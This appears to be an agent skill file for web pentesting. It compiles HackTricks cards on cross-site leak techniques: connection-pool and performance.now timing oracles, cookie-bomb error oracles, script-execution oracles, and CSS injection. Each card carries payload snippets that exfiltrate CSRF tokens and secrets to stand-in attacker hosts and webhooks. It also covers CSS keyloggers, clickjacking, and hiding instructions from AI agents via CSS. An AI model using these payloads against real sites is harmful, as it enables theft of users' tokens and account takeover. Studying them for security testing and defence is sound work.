---
name: xs-leaks
description: Cross-Site Leaks and XS-Search — inferring cross-origin state one bit at a time through browser side channels. Covers timing oracles (performance.now, event-loop/lazy-image contention, per-destination connection-pool exhaustion), onerror/onload, cache probing, cookie-bomb error oracles, CSS-injection exfiltration, and the Chromium max-URL-length oracle. Triggers: search/filter/profile endpoints whose response size, status, redirect, or timing varies by the victim's logged-in state. Use when a cross-origin page leaks a boolean about the authenticated victim.
---

# xs-leaks — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill consolidates ten cross-origin side-channel techniques for inferring a victim's authenticated state one bit at a time — spanning timing oracles, error/execution oracles, injection-based exfiltration, and the XS-Search taxonomy that ties them together.

**Start here**
- **XS-Search / XS-Leaks** — the master taxonomy (six primitive dimensions, every inclusion method and leak family). Read first to pick an inclusion method + leak technique before reaching for a specific card.

**Timing oracles** (measure a secret-dependent slowdown)
- **XS-Leak via Browser Connection Pool Exhaustion** — lock the global socket pool, time the contended branch.
- **Connection Pool by Destination** — per-destination socket contention; survives global-pool / network-partitioning mitigations.
- **Event-Loop Blocking + Lazy Images** — canvas-gated lazy `<img>` fetches block a Node event loop.
- **performance.now() + Forced Heavy Task** — amplify the hit branch into heavy parse/layout, time an `<object>` embed.
- **performance.now (DOM-clobber + postMessage)** — same-site postMessage oracle; DOM-clobber a feature flag to force the expensive path.

**Error / execution / boolean oracles** (one bit, no timing)
- **Cookie Bomb + Onerror XS-Leak** — inflate cookies so only the heavy branch 431/414s; `onerror` flips the bit.
- **JavaScript Execution XS-Leak** — include as `<script>`; the secret-dependent branch fires an attacker callback.
- **URL Max Length (Client Side)** — Chromium 2 MiB oracle; oversized nav blocks to a readable `about:blank`.

**Injection-based exfil**
- **CSS Injection** — attacker CSS leaks attribute/text-node values via attribute-selector `url()` fetches (also clickjacking/keylogging).

**Overlap & dedup** (nothing is deleted — this only guides reading order)
- Two connection-pool cards: treat **Connection Pool Exhaustion** as primary (fuller treatment, multiple variants); **Connection Pool by Destination** is the supplementary partition-resistant variant.
- Two performance.now cards: **performance.now() + Forced Heavy Task** is the canonical general technique; **performance.now (DOM-clobber + postMessage)** is a concrete same-site instance of it.
- **Event-Loop Blocking + Lazy Images** restates the lazy-image/canvas variant already sketched inside Connection Pool Exhaustion — use the standalone card as primary for that variant.
- **Cookie Bomb** and **URL Max Length** are the same "push the request over a length limit" idea; Cookie Bomb is primary (cookie-driven), URL Max Length the no-cookie substitute.
- **CSS Injection** has a dedicated `css-injection` sibling skill; this card is the XS-Leak-focused subset.

## Cross-references (full text lives in the sibling skill)

- `blocking-main-page-to-steal-postmessage.md` — primary home: `postmessage` skill
- `cookie-bomb.md` — primary home: `cookie-security` skill
- `dangling-markup-html-scriptless-injection.md` — primary home: `dangling-markup` skill
- `sensitive-information-exfiltration.md` — primary home: `misc` skill

## Cards

<!-- card:connection-pool-by-destination-example.md -->
### ▸ Connection Pool by Destination (XS-Leak)
*source: `methodology/cards/vuln/connection-pool-by-destination-example.md`*

# Connection Pool by Destination (XS-Leak)

`pentesting-web/xs-search/connection-pool-by-destination-example.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/connection-pool-by-destination-example.md)

> A per-destination connection-pool XS-Leak: attacker-rendered HTML inside the victim origin saturates the 6-concurrent-connection queue for a specific resource, and a single timed request reveals whether secret-dependent markup is present, leaking data char-by-char.

## Fire when you see (fingerprints)
- HTML injection rendered inside the victim origin (e.g. notes/comments) reachable via injection + CSRF
- A fixed same-origin subresource all pages load (e.g. /js/purify.js) usable as the contended destination
- App has create/remove style state (forms) that re-render attacker content into target-origin windows
- Form submissions that open responses in auxiliary windows (target="xxx"/target="_blank")


## Detection
- Inject a note containing >6 <img src=/js/purify.js?i> tags to fill the per-destination socket queue
- Time a <script src=/js/purify.js?rand> load: slower load == the contended (injected) note survived; faster == the other note survived
- Calibrate against known positive/negative controls


## Exploitation
- Build payload: `${prefix}${letter}` followed by ~78 `<img/src=/js/purify.js?i>` tags; add_note() it
- Remove note index 1 so only the flag note OR the injection note remains
- timeScript() a random-query <script> to /js/purify.js and measure onerror timing; >100ms threshold => letter matched
- Iterate alphabet, append matched letter to prefix, repeat to extract the secret character by character


## Escalation
- Char-by-char exfiltration of a secret string rendered in the victim origin (e.g. CTF flag, private token/content)


## Bypasses
- Narrow per-destination (same scheme/host/port/destination) oracle survives global connection-pool mitigations and cache/network partitioning that kill the classic 256-socket trick
- Random query string (purify.js?${Math.random()}) avoids warm cache that would erase the timing signal
- Uses parser-driven <script> as timer rather than fetch(), which may not contend identically


## Payloads
```
const payload = `${prefix}${letter}` + Array.from(Array(78)).map((e,i)=>`<img/src=/js/purify.js?${i}>`).join("")
x.src = "https://victim/js/purify.js?" + Math.random(); x.onerror = ()=>resolve(Date.now()-start)
if (time > 100) return 1; // letter present
```


## Tools
- terjanq safelist.html gist (SekaiCTF 2022 exploit)


## Notes
- NOT the classic global 'block 255 sockets, measure the 256th' oracle — it is a same-destination contention oracle
- Requires attacker flows and probe to stay in the same network bucket/partition as the victim-generated requests


## Related
- connection-pool-example.md
- xsleaks.dev Connection Pool
- xs-search / XS-Leaks README (defenses)

---

<!-- card:connection-pool-example.md -->
### ▸ XS-Leak via Browser Connection Pool Exhaustion
*source: `methodology/cards/vuln/connection-pool-example.md`*

# XS-Leak via Browser Connection Pool Exhaustion

`pentesting-web/xs-search/connection-pool-example.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/connection-pool-example.md)

> A cross-origin timing side channel where an attacker exhausts the browser's limited socket pool so that the load-time of a cross-site resource (e.g. whether a victim's page/post contains the flag) leaks state one character at a time.

## Fire when you see (fingerprints)
- Victim app renders attacker-influenced content ordered alphabetically (posts/notes/search results) so presence/absence shifts load behaviour
- CSRF-reachable create/delete/edit endpoints (e.g. POST /create, POST /remove, /edit/{id}) usable from a cross-origin form
- Cookies set SameSite=Lax (so top-level navigation / window.open carries them) within the 2-minute Lax-POST window
- A search or list endpoint whose response size/time depends on a secret match (e.g. /tasks?search=dice{ )
- Bot/admin that visits an attacker-supplied URL


## Detection
- Identify a state-dependent resource whose load time differs when a secret matches vs not
- Confirm you can occupy ~255 sockets (headful Chrome) / ~99 (headless) with long-sleeping cross-origin fetches on distinct origins
- Calibrate a known-slow vs known-fast case to derive a time threshold before brute-forcing
- Measure 5 (or N) probe requests to a neutral origin and compare average latency against the threshold


## Exploitation
- Block SOCKET_LIMIT-1 sockets with fetch() to a sleep-server across distinct subdomains (DNS wildcard), mode:no-cors, held via AbortController
- Trigger the victim navigation (window.open with random query to defeat cache) so the target's own requests compete for the last free socket
- Time a batch of probe fetches to a neutral host (example.com) with performance.now(); longer time => target was loading many resources => secret matched that branch
- Exploit variant 1 (safelist): CSRF-create a post prefixed with known flag + many <img> loads, delete index 0, infer alphabetical ordering vs flag from socket contention
- Exploit variant 2 (Huli): use lazy-loaded <img loading=lazy> under a tuned <canvas height> threshold so 'A'-prefixed notes load images but 'Z'-prefixed do not; binary-search the charset
- DiceCTF carrot variant: CSRF to inflate the flag page's title to ~1,000,000 chars so the flag page itself loads slowly, then connection-pool-time its access
- Exfiltrate leaked chars via navigator.sendBeacon / fetch to attacker webhook/ngrok


## Escalation
- Full character-by-character exfiltration of a secret (flag, CSRF-protected content, search-indexed PII) from a logged-in victim's cross-origin session
- Chain CSRF (content injection + deletion) with the timing oracle to build a self-driving leak loop


## Bypasses
- Use window.open rather than fetch for the victim navigation so SameSite=Lax cookies are sent
- Random query strings + cache:no-store to defeat HTTP caching of probe requests
- Binary search over the charset to cut requests when the oracle is stable


## Payloads
```
for(i=0;i<255;i++) fetch(`http://${i}.sleepserver.com/sleep/60`,{mode:'no-cors',signal:controller.signal})
window.open('https://target/?'+Math.random().toString(36).slice(2),'pwn')
payload += `<img src=js/purify.js?${i.toString(36)}>` // distinct URLs respecting CSP
str+'<br><canvas height="3350px"></canvas><br>'+Array.from({length:20}).map((_,i)=>`<img loading=lazy src=/?${i}>`).join('')
x.title.value='A'.repeat(1000000); x.action='https://carrot-INSTANCE.mc.ax/edit/0'; x.submit() // CSRF inflate
```


## Tools
- sleep-server (npm) with DNS wildcard subdomains to freeze blocked sockets
- ngrok / attacker webhook for exfil
- performance.now() timing
- puppeteer/headless admin bot for testing thresholds


## Notes
- Modern browsers weaken the GLOBAL shared socket pool: Firefox State/Network Partitioning partitions connection pooling; Brave shipped pool-party mitigations — prefer same-partition scenarios or the per-destination connection-pool variant
- HTTP/2 connection coalescing means different hostnames may reuse the same socket if they share backend/cert; HTTP/1.1/2/3 may reuse connections — if socket blockers stop working, suspect reuse/coalescing before assuming the leak died
- Thresholds are empirical: average multiple rounds, warm-up round, keep same credentials mode, cache:no-store; recalibrate per browser/profile/headless-vs-headful run
- CTF-origin technique (Sekai 2022 safelist, DiceCTF 2022 carrot) — portability to real targets is reduced by partitioning


## Related
- connection-pool-by-destination-example.md
- xs-search (XS-Leaks)
- CSRF
- CSP

---

<!-- card:cookie-bomb---onerror-xs-leak.md -->
### ▸ Cookie Bomb + Onerror XS-Leak
*source: `methodology/cards/vuln/cookie-bomb---onerror-xs-leak.md`*

# Cookie Bomb + Onerror XS-Leak

`pentesting-web/xs-search/cookie-bomb-+-onerror-xs-leak.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/cookie-bomb-+-onerror-xs-leak.md)

> Stuff a victim's browser with many/large cookies for the target origin so that only the 'positive' (heavier/redirect) state of a cross-origin endpoint crosses server header/URL limits and returns an error, flipping a <script> onerror/onload boolean into a cross-site search oracle.

## Fire when you see (fingerprints)
- App feature that turns controlled input names/values into Set-Cookie (e.g. save-preference endpoints)
- Target endpoint whose two states (hit vs miss) differ in redirect chain length or URL length
- Cookies SameSite=None, or a first-party context obtainable via window.open popup
- Post-auth redirects that reflect attacker-controlled data into the URL (grows with guessed prefix)
- Server behind Cloudflare (128KB request headers / 16KB URL edge limits) or Apache (LimitRequestFieldSize ~8KB)


## Detection
- Find an endpoint with distinguishable hit/miss states (e.g. search match vs no-match)
- Confirm you can set arbitrary cookies on the target origin (first-party) or via popup
- Probe a short endpoint first; if script load fails without hitting target, pivot to popup/first-party flow
- Observe that only the heavy branch returns 431/414/400 once cookies are inflated


## Exploitation
- Cookie bomb: fire many oversized form submissions into a Set-Cookie endpoint (via window.open top-level window for first-party jar) until the 'heavy' request branch consistently errors
- Error-event oracle: load cross-origin endpoint as <script>; onload=>false (loaded), onerror=>true (4xx/5xx/wrong MIME/blocked)
- Force positive state heavier: chain an extra redirect only when predicate true, or make redirect URL reflect unbounded user input so it grows with guessed prefix
- Character-by-character XS-Search: iterate alphabet, append candidate char to known prefix, probe, keep char whose probe triggers onerror, exfil via navigator.sendBeacon
- de Bruijn cookie packing: append deBruijn(k,n) sequence to cookie values to pack guesses efficiently so the heavy branch is heavier only for the correct prefix


## Escalation
- Leak secret/token/flag content cross-origin character by character (XS-Search) without reading any cross-origin response body - the onload/onerror boolean is the only signal needed


## Bypasses
- 3rd-party cookie blocking (Chrome Tracking Protection, Safari/Firefox defaults, CHIPS): use window.open + auto-submit to make cookies first-party; or run oracle inside popup via same-site gadget and relay bit via postMessage/BroadcastChannel
- If <script> is filtered, use <link rel=stylesheet> or <img> as alternate onload/onerror oracle
- Firefox 139/ESR 128.11 (CVE-2025-5266) suppresses onerror for some redirected cross-origin responses -> diversify oracle (link/img/fetch with mismatched MIME) and fingerprint victim UA
- Bust caches with random #fragment or ?r= and distinct window names


## Payloads
```
script.src=url; script.onload=()=>r(false); script.onerror=()=>r(true)
probeCSS via <link rel=stylesheet> onload/onerror
plantFirstPartyCookies(endpoint, fields): oversized form inputs (value + '_'.repeat(400+120*i)) auto-submitted into Set-Cookie endpoint via window.open
deBruijn(k,n,alphabet) generator to pack guesses into cookie values
alphabet='etoanihsrdluc_0123...{}...' incremental prefix search
```


## Tools
- pipedream / attacker beacon endpoint (navigator.sendBeacon exfil)
- window.open for first-party cookie planting


## Notes
- Oracle statuses: 431 Request Header Fields Too Large (cookie bloat), 414 URI Too Long, or server-specific 400 for long request targets
- This is an 'Error Events' XS-Leak; cookie bomb is just a convenient way to push one branch over a server limit
- Adjust bomb size to the stack: Cloudflare 128KB headers / 16KB URL needs more cookies; Apache ~8KB per header line errors earlier
- URL-max-length oracles (no cookies) can substitute when you can force a long request target


## Related
- url-max-length-client-side.md
- hacking-with-cookies/README.md
- xsleaks.dev Error Events

---

<!-- card:css-injection.md -->
### ▸ CSS Injection (XS-Leak / data exfiltration)
*source: `methodology/cards/vuln/css-injection.md`*

# CSS Injection (XS-Leak / data exfiltration)

`pentesting-web/xs-search/css-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/css-injection/README.md)

> Attacker-controlled CSS (or injected style/HTML) that the victim's browser evaluates lets an attacker exfiltrate secret DOM attribute values, text-node content, and other-user UI state, and can be weaponized into CSS-only clickjacking/keylogging inside trusted (e.g. webmail) UIs.

## Fire when you see (fingerprints)
- User input is reflected inside a <style> block, inline style= attribute, or compiled as LESS/SCSS
- App renders attacker HTML/CSS in a trusted context (webmail, support ticket, notification, profile, contenteditable composer)
- Page contains secret-bearing inputs/attributes: input[name=csrf], hidden CSRF tokens, authenticity_token, anti-CSRF value= attributes, href with ?token=
- Sanitizer allows url(), image-set(), @import, @font-face, custom properties (--var), or label[for]
- Ability to iframe the injectable page OR send multiple links to the victim (for CSS re-evaluation)
- No/weak CSP restricting img-src / font-src / style-src external resources


## Detection
- Inject CSS that loads an external resource: input[name=x][value^="a"]{background:url(//attacker/a)} and watch for the callback
- Confirm you can frame the vulnerable page (needed to re-trigger CSS evaluation) or send many payload links
- For contenteditable composers: copy <style>*{color:red}</style> as HTML and paste; a brief red flash confirms CSS wins the race before sanitization
- Recon labelable targets with document.querySelectorAll('input[id],button[id],select[id],textarea[id]') to find label[for] clickjacking targets
- Check whether target input is type=hidden (no background fetch) -> need sibling ~ workaround
- Diff raw stylesheet against serialized CSSOM (keyframe names, mediaText) to find sanitizer differentials


## Exploitation
- Attribute-selector value brute force: input[name=csrf][value^="X"]{background-image:url(//attacker/X)} to leak prefix char-by-char
- Hidden-element bypass: target following siblings with general sibling combinator input[...]~*{background-image:url(...)}
- Blind attribute selector: combine :has() and :not() (html:has(input[name^="m"]):not(input[name="mytoken"])) to leak from unknown/blind pages
- @import recursive exfiltration (Pepe Vila): victim imports attacker stylesheet once; server streams successive @import + attribute-selector rounds leaking first+last char each round until whole secret recovered
- Single-stylesheet overlapping-fragment recovery: use *= substring presence oracle (href*="c2e") across many fragments at once, reconstruct token via de-Bruijn-style path joining when repeated @import is blocked
- Inline-style-only exfil: --val:attr(title); --steal:if(style(--val:"1"):url(/1);else:url(/2)); background:image-set(var(--steal)) -- reads same-element attr with no selectors/external sheet
- Error-based XS-Search: @font-face custom font fetched only if a cross-origin resource (favicon.ico in <object>) fails to load
- :target / Scroll-to-Text-Fragment oracle: :target::before{content:url(...)} with #:~:text=Administrator confirms presence of text on page
- @font-face unicode-range: external font fetched only when specific unicode chars present in the page text node
- Text-node ligature exfil: SVG font glyphs with huge horiz-adv-x + scrollbar background url() oracle detects char sequences by width change
- Charset leak with default fonts (no external assets): Comic Sans local font + unicode-range + animation widening div + scrollbar overflow oracle
- CSS-only clickjacking: fullscreen :before/:after with huge z-index inherits trusted element's click handler; chain overlays by z-index for multi-step actions
- Label-based UI activation: retained <label for="id"> activates labelable controls (ribbons, checkboxes, inputs) whose id is outside the untrusted subtree
- select-based keylogger: option+option:checked{background:url(?k=a)} detects typed option via :checked/:has()/adjacent-sibling; disguise with appearance:none;-webkit-text-security:disc


## Escalation
- Exfiltrate CSRF tokens -> forge authed state-changing requests as the victim
- Leak login/session tokens embedded in href attributes -> account takeover
- Chain CSS rendering disparity with indirect prompt injection: humans see benign :before/:after text while an AI agent reads hidden HTML and executes attacker steps
- CSS gadget: post-sanitization JS that appends data-* driven styles (position:fixed) + !important breaks out of the message pane into trusted UI
- Clipboard-race compact token recovery against 12-char hex login tokens inside longer attributes


## Bypasses
- Hidden input (no background): general sibling combinator ~ to style a visible following element
- Repeated @import blocked: single-stylesheet overlapping fragment (*=) method
- Image proxy / CSP allowlist bypass via parser differentials: calc(...)url(...), comments inside unquoted url(), escapes url(/\0a/evil), url(/\5c/...), unresolved custom-property fallbacks var(--x,'//attacker')
- if() equality requires double quotes for string literals (single quotes silently fail to match)
- CSSOM-serialization sanitizers: escaped bytes decode into } * : or full declarations during serialization, escaping selector prefixing
- Blocked outbound requests: digit-specific @font-face metrics to count chars then expose only matching link so victim's NEXT click exfiltrates


## Payloads
```
input[name="csrf"][value^="a"]{background-image:url(https://attacker.com/exfil/a)}
input[name="csrf"][value^="csrF"] ~ *{background-image:url(https://attacker.com/exfil/csrF)}
html:has(input[name^="m"]):not(input[name="mytoken"]){background:url(/m)}
@import url("//attacker.com:5001/start?");
a[href^="https://target/?token="]{&[href*="c2e16"]{background:url(//attacker/s/c2e16)}}
<div style='--val:attr(title);--steal:if(style(--val:"1"):url(/1);else:url(/2));background:image-set(var(--steal))' title=1>
:target::before{content:url(http://attacker/?Administrator)} ... #:~:text=Administrator
@font-face{font-family:poc;src:url(http://attacker/?A);unicode-range:U+0041}
<label for="RibbonModeToggle">Open UI</label>
option+option:checked{background:url(https://attacker/?k=a)}
background:image-set(var(--x,'//attacker.tld/open'));
content:url(/\5c/user.fm/uid.fastmail.com/track);
```


## Tools
- blind-css-exfiltration (hackvertor, github.com/hackvertor/blind-css-exfiltration)
- Pepe Vila @import PoC (gist cgvwzq/6260f0f0a47c009c87b4d46ce3808231)
- Burp AT skill (generates overlapping-fragment stylesheet + stitching script)
- InlineStyleAttributeStealer.bambda (Burp Custom Action for nested inline-style brute force)
- fontforge (build SVG ligature fonts -> woff)
- PortSwigger css-the-bomb-inside-your-inbox materials repo


## Notes
- Prerequisites: payload must allow long selectors; need CSS re-evaluation (frame the page or many links); external resources may be CSP-restricted
- Presence oracle (*=) reports substring occurs somewhere, NOT position or occurrence count
- input[value$=...] keyloggers usually fail because typing changes the DOM property not the HTML attribute - use styled select instead
- Scroll-to-Text-Fragment is constrained: matches words/sentences only, top-level browsing context only, requires user-activation gesture
- Inline-style attr()+if()+image-set() works on Chromium at time of research; best for finite/enumerable value spaces (IDs, flags, short usernames)
- LESS @import (inline) makes compiler fetch and embed a resource -> CSS-injection + XS-Leak primitive when attacker input compiled as LESS


## Related
- xs-search (XS-Leaks)
- clickjacking
- content-security-policy-csp-bypass
- HTML injection
- AI/AI-Prompts (indirect prompt injection)
- less-code-injection

---

<!-- card:event-loop-blocking---lazy-images.md -->
### ▸ XS-Leak: Event-Loop Blocking + Lazy Images
*source: `methodology/cards/vuln/event-loop-blocking---lazy-images.md`*

# XS-Leak: Event-Loop Blocking + Lazy Images

`pentesting-web/xs-search/event-loop-blocking-+-lazy-images.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/event-loop-blocking-+-lazy-images.md)

> Cross-site boolean oracle that converts conditional native lazy-image loading into a timing side channel by making those image fetches contend with attacker-timed requests, leaking data (e.g. CTF flag chars) without observing the image requests directly.

## Fire when you see (fingerprints)
- Target renders attacker-injectable posts/content in a deterministic order (e.g. alphabetical) and allows HTML injection
- App serves content from a Node.js endpoint whose event loop can be blocked by many concurrent image requests to '/'
- Image requests not directly observable due to CSP / img-src restriction / Cache-Control: no-store
- Native loading=lazy images whose fetch depends on viewport position
- Ability to create+remove posts to reset the oracle (e.g. /create and /remove endpoints)


## Detection
- Inject a post whose content pushes lazy <img> in/out of the lazy-load threshold depending on alphabetical position relative to the secret
- Issue many timed fetch() requests to the target while the victim bot renders; classify slow (images loading, post before flag) vs fast (images not loaded, post after flag)
- Calibrate canvas height empirically per browser/mode (local vs headless) - e.g. 1850px local raised to 3350px for remote headless bot
- Average/median many samples (e.g. 30 requests) and pick a threshold (e.g. >=1000ms) between the A-case (~1500ms) and Z-case (~700ms)


## Exploitation
- Inject post = secret-guess char + <canvas height=NNNNpx> + 20x <img loading=lazy src=/?i>; a big canvas fills the screen so injected lazy images load only when the injected post renders first (char alphabetically before flag)
- Open the posts page multiple times (window.open x5) to drive the victim render and trigger the conditional image loads
- Measure contention: time 30 no-cors fetch() to TARGET/?test; slowdown from server-side event-loop blocking OR socket/connection saturation reveals the boolean
- Linear/binary search the charset per position, deleting the probe post each round to keep the oracle clean


## Escalation
- Leak a secret string (CTF flag) character-by-character cross-site
- Generalizable Boolean oracle: same visibility-gated-fetch idea works with nested <object>/<iframe srcdoc> trees and responsive images (srcset+sizes) for SS-Leaks


## Bypasses
- Works despite CSP/img-src blocking direct observation of the image request, and despite Cache-Control: no-store (uses timing, not callback)
- Document-Policy: force-load-at-top and some privacy defenses can DISABLE the load-on-scroll/viewport oracle (defensive note)


## Payloads
```
inp.value = str + '<br><canvas height="3350px"></canvas><br>' + Array.from({length:20}).map((_,i)=>`<img loading=lazy src=/?${i}>`).join('')
timing loop: for(i<30){s=performance.now(); await fetch(TARGET+'/?test',{mode:'no-cors'}).catch(()=>1); t+=performance.now()-s} isFound = t>=1000
window.open(TARGET) x5 to force victim render
```


## Notes
- Does NOT need an external image callback (unlike connection-pool variant) - only a measurable slowdown from event-loop blocking or connection contention
- Fragile; calibrate per environment: Chromium lazy thresholds reduced (~1250px on 4G, ~2500px slower links); unspecified image sizes may be treated 0x0 and eagerly fetched, destroying signal
- Give lazy images explicit size; add cache-buster to every image URL; native lazy only defers when JS enabled
- If performance.now() too noisy, fall back to requestAnimationFrame/MessageChannel/PerformanceObserver longtask


## Related
- pentesting-web/xs-search/connection-pool-example.md
- pentesting-web/xs-search/performance.now-+-force-heavy-task.md

---

<!-- card:javascript-execution-xs-leak.md -->
### ▸ JavaScript Execution XS-Leak Oracle
*source: `methodology/cards/vuln/javascript-execution-xs-leak.md`*

# JavaScript Execution XS-Leak Oracle

`pentesting-web/xs-search/javascript-execution-xs-leak.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/javascript-execution-xs-leak.md)

> Cross-origin Boolean oracle: include a target endpoint via classic <script src> and detect whether the secret-dependent branch reflects attacker text as executable JS that fires a callback, leaking data char-by-char.

## Fire when you see (fingerprints)
- Authenticated cross-origin target whose response differs by a secret-dependent branch
- Search/debug endpoints accepting callback / cb / jsonp / hint / msg params or a reflected prefix/suffix
- One branch returns attacker-controlled text that parses as valid JavaScript; other branch does not
- JSONP-style endpoints
- Endpoint includable as a classic (no-cors) script


## Detection
- Load target as <script src> and observe whether an attacker callback like window.parent.foo() fires
- Use fresh script element per probe; onload vs onerror plus callback-fired as the signal
- Add cache-buster ?r=${crypto.randomUUID()} for reliability
- Inspect target response headers (MIME, nosniff, CSP) before discarding an endpoint
- One bit per request, simple callback side effect


## Exploitation
- Negative state: attacker text reflected into a JS-parsed context so window.parent.foo() executes; positive state: no callback
- probe(url) returns Promise resolving hit flag; miss() callback sets hit=false
- Iframe-per-candidate brute force walking a flag charset, exfil via fetch to webhook on success
- Syntax-preserving prefix/suffix: close string/arg, inject callback, comment trailing bytes


## Escalation
- Brute-force a secret/flag character-by-character cross-origin without timing measurement
- Exfiltrate recovered secret to attacker webhook


## Bypasses
- Use classic <script src> without crossorigin (no-cors fetch) - do NOT use type=module (modules require CORS)
- CORB may turn a protected response into an empty valid script: switch signal to callback-vs-no-callback / onload-vs-onerror
- Mix execution oracle with script load events (onload/onerror) when endpoint is unstable across browsers


## Payloads
```
<script src="https://target/search?query=${guess}&hint=foo()"></script>
showResult("");window.parent.foo();//");
fetch("https://webhook.site/<id>?flag=" + flag)
flagChars = "_0123456789abcdefghijklmnopqrstuvwxyz}ABCDEFGHIJKLMNOPQRSTUVWXYZ"
```


## Tools
- webhook.site (OOB)
- browser (classic script inclusion)


## Notes
- This is an execution oracle, not a timing oracle
- X-Content-Type-Options: nosniff blocks execution unless MIME is a JS MIME (application/javascript, text/javascript) - text/plain/html/JSON branch gets blocked
- Strict CSP (script-src 'none') on the target response can kill the attacker-controlled branch
- Strongest when the negative branch is fully attacker-controlled JS; partial reflection becomes a payload-shaping problem


## Related
- xs-search/README.md
- cookie-bomb-+-onerror-xs-leak.md
- performance.now-example.md

---

<!-- card:performance.now---force-heavy-task.md -->
### ▸ XS-Search via performance.now() + Forced Heavy Task
*source: `methodology/cards/vuln/performance.now---force-heavy-task.md`*

# XS-Search via performance.now() + Forced Heavy Task

`pentesting-web/xs-search/performance.now-+-force-heavy-task.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/performance.now-+-force-heavy-task.md)

> A cross-site timing leak where the attacker amplifies the hit branch into much heavier parse/layout/validation work and measures the difference with performance.now() (or the Long Tasks API) around a cross-origin embed to extract a secret character by character.

## Fire when you see (fingerprints)
- Authenticated endpoint embeddable cross-origin via <object>/<iframe> (SameSite/CSP permitting)
- Search/preview/render endpoint whose response size or DOM/layout work changes on a hit
- Reflection of large attacker-controlled body only on a match
- Validation/highlighting/diff/regex (ReDoS-style) gadget that only runs expensive path on a hit


## Detection
- Warm up with dummy probes, then calibrate a threshold from known-hit and known-miss samples
- Measure end-start around object.onload of a cross-origin <object> sized 2000x2000
- Alternatively observe PerformanceObserver 'longtask' entries (>=50ms) as a coarse boolean oracle
- Classify each candidate with median/average of multiple runs vs threshold


## Exploitation
- Craft candidate query so a hit forces a much larger reflected body / more DOM nodes / expensive client-side processing
- Embed target in large fixed-size <object> and time load via performance.now()
- Iterate charset extending known flag prefix; when timing >= threshold, accept the char and continue


## Escalation
- Full secret/flag extraction character-by-character once a reliable hit/miss timing delta exists
- Pair with same-site HTML injection to embed authenticated endpoint and turn hit/miss into timing oracle


## Bypasses
- Defeat HTTP cache with random query params / filler so probes don't collapse
- Avoid compression masking by increasing DOM/layout work, not just repeated text (gzip/brotli shrink repeats)
- Keep embedded viewport large and deterministic so rendering cost isn't hidden
- Long Tasks API as fallback oracle when timer precision is coarsened


## Payloads
```
object.width='2000px'; object.height='2000px'; object.data=url; object.onload=()=>resolve(performance.now()-start)
search=${char}&msg=<char>.repeat(1000000)  // amplify hit-branch body
new PerformanceObserver(list=>...).observe({type:'longtask',buffered:true}); return Math.max(0,...longtasks)>=50
```


## Tools
- performance.now()
- PerformanceObserver (longtask)
- deelay.me (delay proxy, used in PoC)
- attacker VPS HTTP listener


## Notes
- Oracle is the forced WORK gap, not just request time; needs multi-millisecond delta in 2025+ (coarsened timers)
- Cross-origin isolation (COOP/COEP) gives finer timers but usually conflicts with embedding cross-origin targets; assume non-isolated attacker page
- Verify embedding reaches authenticated state: SameSite, 3rd-party cookies, CSP frame-ancestors, X-Frame-Options, CORP, Fetch Metadata can block it
- Add timeouts/error handling since object/iframe load events aren't guaranteed


## Related
- XS-Leaks execution timing
- event-loop-blocking-+-lazy-images.md
- HTML injection (same-site)

---

<!-- card:performance.now-example.md -->
### ▸ performance.now XS-Search Timing Oracle (DOM-clobber + postMessage)
*source: `methodology/cards/vuln/performance.now-example.md`*

# performance.now XS-Search Timing Oracle (DOM-clobber + postMessage)

`pentesting-web/xs-search/performance.now-example.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/performance.now-example.md)

> A same-site postMessage XS-Search oracle that leaks a secret (e.g. a flag/note) character-by-character by timing how long a victim page's search() branch blocks the shared event loop, after DOM-clobbering a feature flag to force the expensive code path.

## Fire when you see (fingerprints)
- postMessage handler that writes attacker HTML into innerHTML via a 'preview'/'search' op
- origin check using e.origin.endsWith("somedomain") rather than an exact-origin comparison
- handler does not validate e.source or individual message fields
- a client-side search/highlight feature gated by a global flag (e.g. window.enable_experimental_features) that can be DOM-clobbered
- same-site subdomain the attacker controls (co-location in same renderer process)
- search routine that appends <mark> highlights / re-renders results per match


## Detection
- Send only the 'preview' message first, then confirm the named <img> survives sanitization and that a later 'search' reaches the expensive branch
- Calibrate with a known-hit prefix vs a known-miss random value; a true hit should block the loop far longer (threshold e.g. >200ms)
- If hit/miss distributions overlap, the fixed threshold is not usable on that browser/bot
- Check PerformanceObserver.supportedEntryTypes.includes("longtask") before using the long-task variant
- Measure actual frame/process placement (Site Isolation may move cross-site frames to another renderer, emptying the observer)


## Exploitation
- Attacker page embeds an iframe to the victim same-site origin
- Per candidate char: postMessage {op:preview, payload:'<img name="enable_experimental_features">'} to DOM-clobber the feature global so search() stops returning early
- postMessage {op:search, payload: flag+candidate}, then await sleep(1) and read performance.now() delta
- Large delay => victim took the expensive (matching) branch => candidate correct; append and continue
- Exfiltrate recovered prefix via new Image().src='//exfil.host/log?'+prefix


## Escalation
- Extract full secret/flag by iterating the alphabet per position in a loop
- Pivot to heavier-positive-branch forcing when signal is noisy on headless bots


## Bypasses
- e.origin.endsWith() substring check bypassed by an attacker origin whose serialized origin ends with the trusted suffix
- DOM-clobbering survives an HTML sanitizer that keeps harmless named elements, shadowing an expected global


## Payloads
```
<img name="enable_experimental_features">
w.postMessage({op:'search', payload: flag}, '*')
return performance.now() - t1 > 200
entries.some(e => e.startTime >= started && e.duration >= 50)
```


## Tools
- performance.now()
- PerformanceObserver (type:longtask, buffered:true)
- Promise.race timeout fallback (should return a distinct 'timeout' value, not true, to avoid false hits)


## Notes
- Message-only oracle: no request per guess, so do NOT cache-bust; each guess runs search() against note already in memory
- Reset accumulated DOM between probes (recreate iframe per guess) when highlights are appended but never cleared
- Classify using median/average of several probes, not a single run
- Long-task observer only sees tasks in its own top-level page, not popups/other-process frames
- Cross-site version often loses victim cookies to SameSite=Lax/Strict; needs same-site foothold or top-level nav/popup variant


